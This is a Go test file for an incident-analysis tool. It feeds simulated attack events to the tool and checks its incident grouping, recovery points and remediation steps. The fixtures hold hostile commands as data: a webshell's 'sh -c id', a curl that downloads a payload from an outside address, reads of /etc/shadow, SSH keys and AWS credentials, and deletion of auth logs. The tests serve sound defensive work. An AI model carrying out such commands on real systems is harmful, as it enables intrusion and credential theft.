package incident

import (
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

// attackAt is a small attack on one host: a webshell starts programs.
func attackAt(b *tb, host string, at time.Duration) {
	b.add(at, event.Exec, event.Event{Host: host, PID: 100, PPID: 1, User: "www-data", Exe: "/bin/sh", Cmd: "sh -c id"})
	b.add(at+s(5), event.FileRead, event.Event{Host: host, PID: 101, User: "www-data", Exe: "/bin/cat", Path: "/etc/shadow"})
}

func snap(b *tb, at time.Duration, host, id, asset, verdict string) {
	b.add(at, event.BackupSnapshot, event.Event{Host: host, Attrs: kv{"id": id, "asset": asset, "verdict": verdict}})
}

func recoveryOf(t *testing.T, b *tb, host, asset string) RecoveryPoint {
	t.Helper()
	res := b.result()
	if len(res.Incidents) != 1 {
		t.Fatalf("%d incidents", len(res.Incidents))
	}
	for _, rp := range res.Incidents[0].Recovery {
		if rp.Host == host && rp.Asset == asset {
			return rp
		}
	}
	t.Fatalf("no recovery point for %s %s in %+v", host, asset, res.Incidents[0].Recovery)
	return RecoveryPoint{}
}

func TestASnapshotMarkedBadBeforeTheFirstFindingMovesTheOnsetBack(t *testing.T) {
	b := newTB(t)
	snap(b, h(10), "web1", "s10", "/srv", "clean")
	snap(b, h(20), "web1", "s20", "/srv", "")
	snap(b, h(25), "web1", "s25", "/srv", "suspect") // the data was already bad at 25h
	snap(b, h(28), "web1", "s28", "/srv", "clean")
	attackAt(b, "web1", h(30))
	rp := recoveryOf(t, b, "web1", "/srv")
	if rp.Snapshot != "s20" || rp.Onset != t0.Add(h(25)) || !strings.Contains(rp.Reason, "snapshot s25, marked suspect, is older than the first finding") {
		t.Fatalf("%+v", rp)
	}
	if rp.Verdict != "" || !strings.Contains(rp.Reason, "gave no verdict") {
		t.Fatalf("a snapshot with no verdict is allowed, and says so: %+v", rp)
	}
}

func TestNoSnapshotMeansRebuild(t *testing.T) {
	b := newTB(t)
	snap(b, h(29)+m(30), "web1", "too-new", "/srv", "clean") // less than the margin before the onset
	snap(b, h(31), "web1", "after", "/srv", "clean")
	attackAt(b, "web1", h(30))
	rp := recoveryOf(t, b, "web1", "/srv")
	if !rp.Rebuild || rp.Snapshot != "" || !strings.Contains(rp.Reason, "rebuild instead of restoring") || len(rp.Rejected) != 2 {
		t.Fatalf("%+v", rp)
	}
	// And a host with no backup records at all.
	b = newTB(t)
	attackAt(b, "web1", h(30))
	rp = recoveryOf(t, b, "web1", "")
	if !rp.Rebuild || !strings.Contains(rp.Reason, "no backup records for this host") {
		t.Fatalf("%+v", rp)
	}
	steps := newTB(t)
	attackAt(steps, "web1", h(30))
	var found bool
	for _, st := range steps.result().Incidents[0].Remediation {
		found = found || (st.Phase == "restore" && strings.HasPrefix(st.Action, "Rebuild web1 from a known-good image"))
	}
	if !found {
		t.Fatal("no rebuild step")
	}
}

func TestEachAssetHasItsOwnRecoveryPoint(t *testing.T) {
	b := newTB(t)
	snap(b, h(10), "web1", "a1", "/srv", "clean")
	snap(b, h(20), "web1", "a2", "/srv", "clean")
	snap(b, h(5), "web1", "b1", "/var/lib/db", "clean")
	snap(b, h(26), "web1", "b2", "/var/lib/db", "infected")
	attackAt(b, "web1", h(30))
	if rp := recoveryOf(t, b, "web1", "/srv"); rp.Snapshot != "a2" {
		t.Fatalf("%+v", rp)
	}
	if rp := recoveryOf(t, b, "web1", "/var/lib/db"); rp.Snapshot != "b1" || rp.Onset != t0.Add(h(26)) {
		t.Fatalf("%+v", rp)
	}
}

func TestTheMarginIsConfigurable(t *testing.T) {
	b := newTB(t)
	snap(b, h(29)+m(30), "web1", "recent", "/srv", "clean")
	snap(b, h(20), "web1", "older", "/srv", "clean")
	attackAt(b, "web1", h(30))
	res := b.result(Config{Margin: 10 * time.Minute})
	if rp := res.Incidents[0].Recovery[0]; rp.Snapshot != "recent" {
		t.Fatalf("%+v", rp)
	}
	res = b.result()
	if rp := res.Incidents[0].Recovery[0]; rp.Snapshot != "older" {
		t.Fatalf("%+v", rp)
	}
}

func TestAttacksFromOneAddressAreOneIncidentWhileCloseInTime(t *testing.T) {
	build := func(gap time.Duration) []Incident {
		b := newTB(t)
		baseline(b)
		for _, c := range []struct {
			host string
			at   time.Duration
		}{{"web1", h(30)}, {"db1", h(30) + gap}} {
			for i := 0; i < 12; i++ {
				b.add(c.at+time.Duration(i)*s(10), event.AuthFail, event.Event{Host: c.host, User: "root", SrcIP: "198.51.100.7"})
			}
			b.add(c.at+m(4), event.AuthOK, event.Event{Host: c.host, User: "root", SrcIP: "198.51.100.7", PID: 77})
		}
		return b.result().Incidents
	}
	if incs := build(10 * time.Hour); len(incs) != 1 || !slices.Equal(incs[0].Hosts, []string{"db1", "web1"}) {
		t.Fatalf("one address, hours apart, two hosts: %d incidents", len(incs))
	}
	if incs := build(40 * time.Hour); len(incs) != 2 {
		t.Fatalf("one address, almost two days apart: %d incidents", len(incs))
	}
}

func TestAttacksFromDifferentAddressesOnDifferentHostsAreSeparate(t *testing.T) {
	b := newTB(t)
	baseline(b)
	for i, c := range []struct{ host, ip string }{{"web1", "198.51.100.7"}, {"app1", "198.51.100.8"}} {
		for j := 0; j < 12; j++ {
			b.add(h(30)+time.Duration(i)*h(10)+time.Duration(j)*s(10), event.AuthFail, event.Event{Host: c.host, User: "root", SrcIP: c.ip})
		}
		b.add(h(30)+time.Duration(i)*h(10)+m(4), event.AuthOK, event.Event{Host: c.host, User: "root", SrcIP: c.ip, PID: 77})
	}
	if incs := b.result().Incidents; len(incs) != 2 {
		t.Fatalf("%d", len(incs))
	}
}

func TestTheHostGapKeepsFindingsOnOneHostTogetherOnlyWhileClose(t *testing.T) {
	build := func(gap time.Duration) int {
		b := newTB(t)
		baseline(b)
		b.add(h(30), event.FileRead, event.Event{PID: 5, User: "x", Exe: "/bin/cat", Path: "/etc/shadow"})
		b.add(h(30)+gap, event.FileWrite, event.Event{PID: 6, User: "y", Exe: "/bin/sh", Path: "/etc/cron.d/other"})
		return len(b.result().Incidents)
	}
	if n := build(3 * time.Hour); n != 1 {
		t.Fatalf("three hours apart on one host: %d", n)
	}
	if n := build(8 * time.Hour); n != 2 {
		t.Fatalf("eight hours apart with nothing shared: %d", n)
	}
}

func TestRemediationForAccountsCredentialsLoggingAndIndicators(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(1), event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": "domain", "ioc_value": "pool.example.net", "label": "miner pool"}}).Time = time.Unix(0, 0).UTC()
	attackAt(b, "web1", h(30))
	b.add(h(30)+m(1), event.AccountCreate, event.Event{User: "eve", Attrs: kv{"shell": "/bin/bash"}})
	b.add(h(30)+m(2), event.AccountModify, event.Event{User: "eve", Attrs: kv{"action": "add-to-group", "group": "sudo"}})
	b.add(h(30)+m(3), event.FileRead, event.Event{PID: 9, User: "www-data", Exe: "/bin/cp", Path: "/home/bob/.ssh/id_ed25519"})
	b.add(h(30)+m(3), event.FileRead, event.Event{PID: 9, User: "www-data", Exe: "/bin/cp", Path: "/home/bob/.aws/credentials"})
	b.add(h(30)+m(4), event.LogTamper, event.Event{Attrs: kv{"what": "auditing disabled"}})
	b.add(h(30)+m(5), event.FileDelete, event.Event{PID: 9, User: "www-data", Exe: "/bin/rm", Path: "/var/log/auth.log"})
	b.add(h(30)+m(6), event.DNSQuery, event.Event{Domain: "x.pool.example.net", SrcIP: "10.0.0.11"})
	b.add(h(30)+m(7), event.FileCreate, event.Event{PID: 9, Exe: "/bin/cp", Path: "/etc/systemd/system/m.service"})
	res := b.result()
	var text []string
	for _, st := range res.Incidents[0].Remediation {
		text = append(text, st.Phase+": "+st.Action)
	}
	all := strings.Join(text, "\n")
	for _, want := range []string{
		"accounts: Delete the account eve created on web1",
		"accounts: Take the accounts added to admin groups on web1 out of them",
		"credentials: Replace the SSH key /home/bob/.ssh/id_ed25519 on web1",
		"credentials: Revoke and reissue the credentials in /home/bob/.aws/credentials on web1",
		"credentials: Reset the password of every local account on web1",
		"logging: Turn logging and auditing back on at web1",
		"logging: Recover the logs and history removed on web1",
		"contain: Block the domain pool.example.net at the resolver",
		"persistence: Remove or restore /etc/systemd/system/m.service on web1 (systemd unit)",
	} {
		if !strings.Contains(all, want) {
			t.Errorf("the playbook lacks %q:\n%s", want, all)
		}
	}
}

func TestManyDroppedFilesAreListedAFewAtATime(t *testing.T) {
	b := newTB(t)
	baseline(b)
	attackAt(b, "web1", h(30))
	for i := 0; i < 30; i++ {
		b.add(h(30)+m(1)+time.Duration(i)*s(1), event.FileCreate, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: fmt.Sprintf("/tmp/.d/f%02d", i)})
	}
	var malware, more int
	for _, st := range b.result().Incidents[0].Remediation {
		if st.Phase == "malware" {
			malware++
			if strings.HasPrefix(st.Action, "And 10 more files") {
				more++
			}
		}
	}
	if malware != maxListed+1 || more != 1 {
		t.Fatalf("%d malware steps, %d summaries", malware, more)
	}
}

func TestRingsAreBoundedAndSayWhatWasLeftOut(t *testing.T) {
	b := newTB(t)
	baseline(b)
	attackAt(b, "web1", h(30))
	for i := 0; i < 40; i++ {
		b.add(h(30)+m(1)+time.Duration(i)*s(1), event.NetConn, event.Event{PID: 100, DstIP: fmt.Sprintf("203.0.113.%d", i+1), DstPort: 443})
	}
	inc := b.result(Config{MaxItems: 15}).Incidents[0]
	if len(inc.Radius.Direct) != 15 || inc.Radius.Dropped["direct"] < 25 {
		t.Fatalf("%d items, dropped %v", len(inc.Radius.Direct), inc.Radius.Dropped)
	}
	if !slices.IsSortedFunc(inc.Radius.Direct, func(a, b Item) int { return a.First.Compare(b.First) }) {
		t.Fatal("items are in time order")
	}
}

func TestAWebShellIncidentStartsFromTheProcess(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(30), event.Exec, event.Event{PID: 100, PPID: 1, Exe: "/usr/sbin/nginx", Cmd: "nginx"})
	b.add(h(30)+m(1), event.Exec, event.Event{PID: 200, PPID: 100, Exe: "/bin/sh", Cmd: "sh -c id"})
	b.add(h(30)+m(2), event.Exec, event.Event{PID: 201, PPID: 200, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/p http://203.0.113.9/p"})
	b.add(h(30)+m(2), event.FileCreate, event.Event{PID: 201, Exe: "/usr/bin/curl", Path: "/tmp/p"})
	inc := b.result().Incidents[0]
	if !inc.Initial.Seen || inc.Initial.Rule != "webserver-shell" {
		t.Fatalf("%+v", inc.Initial)
	}
	var shell, curl bool
	for _, id := range inc.Principals.Processes {
		shell = shell || strings.HasPrefix(id, "process:web1:200:")
		curl = curl || strings.HasPrefix(id, "process:web1:201:")
		if strings.HasPrefix(id, "process:web1:100:") {
			t.Errorf("the web server itself is not what the attacker started: %s", id)
		}
	}
	if !shell || !curl {
		t.Fatalf("%v", inc.Principals.Processes)
	}
	if _, ok := itemFor(inc.Radius.Direct, "file:web1:/tmp/p"); !ok {
		t.Fatalf("%v", inc.Radius.Direct)
	}
}

func TestSessionsFromBeforeTheOnsetAreNotTheAttackers(t *testing.T) {
	b := newTB(t)
	baseline(b)
	// The same address logged in a week before as someone else's login, in a session that is not this attack's.
	b.add(h(2), event.AuthOK, event.Event{User: "carol", SrcIP: "198.51.100.7", PID: 55, Attrs: kv{"ses": "1"}})
	b.add(h(2)+s(1), event.SessionOpen, event.Event{User: "carol", SrcIP: "198.51.100.7", PID: 55, Attrs: kv{"ses": "1"}})
	for i := 0; i < 12; i++ {
		b.add(h(30)+time.Duration(i)*s(10), event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7"})
	}
	b.add(h(30)+m(4), event.AuthOK, event.Event{User: "root", SrcIP: "198.51.100.7", PID: 77, Attrs: kv{"ses": "9"}})
	b.add(h(30)+m(4), event.SessionOpen, event.Event{User: "root", SrcIP: "198.51.100.7", PID: 77, Attrs: kv{"ses": "9"}})
	inc := b.result().Incidents[0]
	if slices.Contains(inc.Principals.Sessions, "session:web1:1") || !slices.Contains(inc.Principals.Sessions, "session:web1:9") {
		t.Fatalf("%v", inc.Principals.Sessions)
	}
}

func TestAWeakFindingBeforeTheAttackIsNotTheOnset(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(25), event.AuthOK, event.Event{User: "admin", SrcIP: "198.51.100.7", PID: 5}) // a new address for admin: weak
	attackAt(b, "web1", h(30))
	// the weak finding shares the attacker's address and the host, so it is in the incident
	for i := 0; i < 12; i++ {
		b.add(h(30)+m(1)+time.Duration(i)*s(5), event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7"})
	}
	b.add(h(30)+m(3), event.AuthOK, event.Event{User: "root", SrcIP: "198.51.100.7", PID: 77})
	inc := b.result().Incidents[0]
	weak := false
	for _, id := range inc.Findings {
		weak = weak || strings.HasPrefix(id, "first-seen-login-")
	}
	if !weak || inc.Onset != t0.Add(h(30)) || inc.First != t0.Add(h(25)) {
		t.Fatalf("weak finding in the incident: %v, onset %v, first %v", weak, inc.Onset, inc.First)
	}
}

func TestAnInitialAccessFindingThatComesAfterOtherStrongActivityIsNotTheWayIn(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(30), event.FileRead, event.Event{PID: 5, User: "x", Exe: "/bin/cat", Path: "/etc/shadow"})
	for i := 0; i < 12; i++ {
		b.add(h(31)+time.Duration(i)*s(5), event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7"})
	}
	b.add(h(31)+m(3), event.AuthOK, event.Event{User: "root", SrcIP: "198.51.100.7", PID: 77})
	inc := b.result().Incidents[0]
	if inc.Initial.Seen || inc.Initial.Rule != "credential-access" || inc.Onset != t0.Add(h(30)) {
		t.Fatalf("the way in came after the first sign, so it was not seen: %+v", inc.Initial)
	}
}

func TestOnlyARootAccountInCommonDoesNotJoinFindings(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(30), event.FileRead, event.Event{PID: 5, User: "root", Exe: "/bin/cat", Path: "/etc/shadow"})
	b.add(h(40), event.FileWrite, event.Event{PID: 6, User: "root", Exe: "/bin/sh", Path: "/etc/cron.d/other"})
	if n := len(b.result().Incidents); n != 2 {
		t.Fatalf("%d incidents: two unrelated things done by root on one host ten hours apart", n)
	}
}

func TestOnlyAnAddressOfOurOwnInCommonDoesNotJoinFindings(t *testing.T) {
	b := newTB(t)
	baseline(b)
	for i, host := range []string{"web1", "db1"} {
		at := h(30) + time.Duration(i)*20*time.Hour
		for j := 0; j < 12; j++ {
			b.add(at+time.Duration(j)*s(10), event.AuthFail, event.Event{Host: host, User: "root", SrcIP: "10.0.0.13"})
		}
		b.add(at+m(4), event.AuthOK, event.Event{Host: host, User: "root", SrcIP: "10.0.0.13", PID: 77})
	}
	if n := len(b.result().Incidents); n != 2 {
		t.Fatalf("%d incidents: the shared address is another of our hosts", n)
	}
}

func TestTwoThingsThatOnlyShareTheRootAccountAreSeparate(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(30), event.Sudo, event.Event{AUID: "mallory", User: "root", Cmd: "id", Outcome: "success"})
	b.add(h(40), event.Sudo, event.Event{AUID: "trent", User: "root", Cmd: "id", Outcome: "success"})
	if n := len(b.result().Incidents); n != 2 {
		t.Fatalf("%d incidents", n)
	}
}

func TestTheEarliestInitialAccessIsTheWayIn(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(1), event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": "ip", "ioc_value": "198.51.100.9", "label": "scanner"}}).Time = time.Unix(0, 0).UTC()
	for i := 0; i < 12; i++ {
		b.add(h(30)+time.Duration(i)*s(10), event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7"})
	}
	b.add(h(30)+m(4), event.AuthOK, event.Event{User: "root", SrcIP: "198.51.100.7", PID: 77})
	b.add(h(30)+m(30), event.AuthOK, event.Event{User: "root", SrcIP: "198.51.100.9", PID: 78}) // another way in, later
	inc := b.result().Incidents[0]
	if inc.Initial.Rule != "brute-force-then-login" || !inc.Initial.Seen {
		t.Fatalf("%+v", inc.Initial)
	}
}

func TestWhenABadSnapshotLeavesNothingEarlierTheReasonSaysWhy(t *testing.T) {
	b := newTB(t)
	snap(b, h(25), "web1", "s25", "/srv", "infected") // the only snapshot before the attack, and it is bad
	attackAt(b, "web1", h(30))
	rp := recoveryOf(t, b, "web1", "/srv")
	if !rp.Rebuild || !strings.Contains(rp.Reason, "snapshot s25, marked infected, is older than the first finding") {
		t.Fatalf("%+v", rp)
	}
}
